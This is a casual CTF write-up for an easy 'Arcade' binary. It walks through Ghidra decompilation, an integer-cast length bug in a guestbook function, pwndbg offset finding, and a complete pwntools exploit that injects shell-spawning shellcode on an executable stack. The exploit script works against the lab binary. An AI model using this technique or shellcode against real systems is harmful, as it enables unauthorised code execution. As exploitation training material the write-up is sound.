---
title: Arcade PWN CHALLENGE
description: >-
  Im still a beginner at binary exploitation, but i found this challenge in
  undisclosable locations... and it had a cool idea, so im gonna share a writeup
  to it guys goodluck!!!
date: '2026-12-04'
tags:
  - Binary Exploitation
published: true
slug: arcade-pwn-challenge
platform: Very secret
difficulty: easy
---
# Arcade 

FUCK THIS STUPID SITE, I HIT CTRL R ON ACCIDENT AND EVERYTHING I WROTE IS GONE.

IM GONNA WRITE IT AGAIN

okay guys so the challenge gave us a binary

---

## Checking the binary security

we're gonna check its security first thing were gonna do:

```
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
```

no protections on it lol, losers..

anyways guys

---

## Disassembling the code

lets disassemble the code now and see whats happening

im gonna use ghidra, (i usually read the assembly for practice and accurate understanding of the binary, but obviously thats gonna take ages if i put it in the writeup)

im gonna throw the functions then we start analysing them right after:

### main

```c
undefined8 main(void)

{
    int iVar1;
    int local_c;

    setvbuf(stdout,(char *)0x0,2,0);
    setvbuf(stdin,(char *)0x0,2,0);
    banner();
    while( true ) {
        menu();
        iVar1 = __isoc99_scanf(&DAT_0040211e,&local_c);
        if ((iVar1 != 1) || (getchar(), local_c == 0)) break;
        if (local_c == 1) {
            leaderboard_fancy();
        }
        else if (local_c == 2) {
            guestbook_sign();
        }
        else if (local_c == 3) {
            settings_menu();
        }
        else if (local_c == 4) {
            admin_panel();
        }
        else if (local_c == 5) {
            credits();
        }
        else if (local_c == 6) {
            help_text();
        }
        else if (local_c == 7) {
            easter_egg();
        }
        else {
            puts("[-] unknown option");
        }
    }
    puts("bye");
    return 0;
}
```

no need to open banner, pretty obvious what it does from the name

then we have menu, same thing, im not gonna open it...

first input is being taken using scanf, its using a %d format specifier to take in integer input. so its not vulnerable.

### leaderboard_fancy

we have leaderboard_fancy:

```c
void leaderboard_fancy(void)

{
    show_highscores();
    puts("(guest cannot edit)");
    return;
}


void show_highscores(void)

{
    puts("1. AAA 99999");
    puts("2. BBB 80000");
    puts("3. CCC 75000");
    return;
}
```

straight up bullshit, so we dont need them

---

## The vulnerable function: guestbook_sign()

we then have guestbook_sign()

```c
void guestbook_sign(void)

{
    int iVar1;
    int local_5c;
    undefined1 local_58 [79];
    byte local_9;

    printf("[*] your entry will be stored at %p\n",local_58);
    printf("[*] how many bytes is your message? ");
    iVar1 = __isoc99_scanf(&DAT_0040211e,&local_5c);
    if (iVar1 == 1) {
        getchar();
        if (local_5c < 0x41) {
            local_9 = (byte)local_5c;
            puts("[*] go ahead:");
            read(0,local_58,(ulong)local_9);
            puts("[*] thanks for signing!");
        }
        else {
            puts("[-] message too long, max 64");
        }
    }
    return;
}
```

lets read it and check if the vulnerability is here.
so again, takes %d format specifier integer input using scanf, not vulnerable, but its asking a question: "how many bytes is ur message" before taking the input

so lets read the rest

first condition is just checking if u give input or not

then its checking if the input u gave is less than 0x41 which is 65 in decimal, so its checking if the number is less than 65, if its not then it says [-] message too long, max 64 and sends us back to the menu

right after that, its casting the integer into byte, and then casting again in the read() function into a long integer.

the buffer that is being filled through the read function is  local_58 which has a size of 79, so if we can make the read function take a size more than 79, then we turn this into a stack buffer overflow

---

## The plan

so the plan is like this :

if we give the input -1, it passes the check, and then it casts it to byte which becomes: 0xFF:

In disassembled machine code, (byte) c produces the exact byte value 0xFF (11111111 in binary), regardless of whether byte is signed or unsigned.

0xFF in decimals is 255

after the ulong cast, the size that the read function reads is now 255, which is bigger than the buffer size (79)

**WE HAVE A BUFFER OVERFLOW GUYS**

also the program gives us the address of the buffer in `  printf("[*] your entry will be stored at %p\n",local_58);`

so our input is like this:

first we pass a 2 to go to the function guestbook_sign()

and then -1 to bypass the check and cause the buffer overflow.

and then we pass the payload

now we dont have a win function so its not ret2win, we are gonna inject our own shellcode since the stack is executable.

```python
from pwn import *

context.binary = elf = ELF("./arcade")
p = process("./arcade")

p.sendlineafter(b"> ", b"2")

p.recvuntil(b"[*] your entry will be stored at ")
buf = int(p.recvline().strip(), 16)

p.sendlineafter(b"[*] how many bytes is your message? ", b"-1")
```

---

## Finding the offset

lets calculate the offset to continue the script:

```
pwndbg> cyclic 200
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab
pwndbg> run
========================================
     RETRO ARCADE  v3.1  (guest mode)   
========================================

[1] highscores  [2] sign guestbook  [3] settings
[4] admin  [5] credits  [6] help  [7] egg  [0] quit
> 2
[*] your entry will be stored at 0x7fffffffd840
[*] how many bytes is your message? -1
[*] go ahead:
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab
[*] thanks for signing!

Program received signal SIGSEGV, Segmentation fault.
0x00000000004015da in guestbook_sign ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
───────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]───────────────────────────────────────────
 RAX  0x18
 RBX  0
 RCX  0x7ffff7f95750 (_IO_stdfile_1_lock) ◂— 0
 RDX  0x7ffff7f95750 (_IO_stdfile_1_lock) ◂— 0
 RDI  0
 RSI  0x7ffff7f94603 (_IO_2_1_stdout_+131) ◂— 0xf95750000000000a /* '\n' */
 R8   0
 R9   0
 R10  0
 R11  0x202
 R12  0x7fffffffd9e8 —▸ 0x7fffffffddf7
 R13  1
 R14  0x7ffff7ffd000 (_rtld_local) —▸ 0x7ffff7ffe2e0 ◂— 0
 R15  0x403e00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401150 (__do_global_dtors_aux) ◂— endbr64
 RBP  0x6161617661616175 ('uaaavaaa')
 RSP  0x7fffffffd898 ◂— 'waaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
 RIP  0x4015da (guestbook_sign+178) ◂— ret 
────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────
   0x4015d6 <guestbook_sign+174>    jmp    guestbook_sign+177          <guestbook_sign+177>
 
   0x4015d8 <guestbook_sign+176>    nop   
   0x4015d9 <guestbook_sign+177>    leave 
 ► 0x4015da <guestbook_sign+178>    ret                                <0x6161617861616177>
    ↓




─────────────────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffd898 ◂— 'waaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
01:0008│     0x7fffffffd8a0 ◂— 'yaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
02:0010│     0x7fffffffd8a8 ◂— 'baabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
03:0018│     0x7fffffffd8b0 ◂— 'daabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
04:0020│     0x7fffffffd8b8 ◂— 'faabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
05:0028│     0x7fffffffd8c0 ◂— 'haabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
06:0030│     0x7fffffffd8c8 ◂— 'jaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
07:0038│     0x7fffffffd8d0 ◂— 'laabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab\n'
───────────────────────────────────────────────────────────────[ BACKTRACE ]────────────────────────────────────────────────────────────────
 ► 0 0x4015da           guestbook_sign+178
   1 0x6161617861616177
   2 0x6261617a61616179
   3 0x6261616362616162
   4 0x6261616562616164
   5 0x6261616762616166
   6 0x6261616962616168
   7 0x6261616b6261616a
──────────────────────────────────────────────────────────────[ LAST SIGNAL ]───────────────────────────────────────────────────────────────
Program received signal SIGSEGV (fault address: 0x0).
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> cyclic -l 0x6161617861616177
Finding cyclic pattern of 4 bytes: b'waaa' (hex: 0x77616161)
Found at offset 88
pwndbg> 
```

offset is 88

---

## Finishing the script

lets continue the script:

```python
offset = 88
shellcodeAddress = buf + offset + 8
shellcode = asm(shellcraft.amd64.linux.sh())
payload = b"A"*offset + p64(shellcodeAddress) + shellcode

p.sendafter(b"[*] go ahead:\n", payload)

p.interactive()
```

---

## Full exploit script

so the full exploit script will be:

```python
from pwn import *
context.binary = elf = ELF("./arcade")
p = process("./arcade")

p.sendlineafter(b"> ", b"2")

p.recvuntil(b"[*] your entry will be stored at ")
buf = int(p.recvline().strip(), 16)

p.sendlineafter(b"[*] how many bytes is your message? ", b"-1")
offset = 88
addr = buf + offset + 8
shellcode = asm(shellcraft.amd64.linux.sh())
payload = b"A" * offset + p64(addr) + shellcode


p.sendafter(b"[*] go ahead:\n", payload)

p.interactive()
```

and when we run it we get a shell woohoo
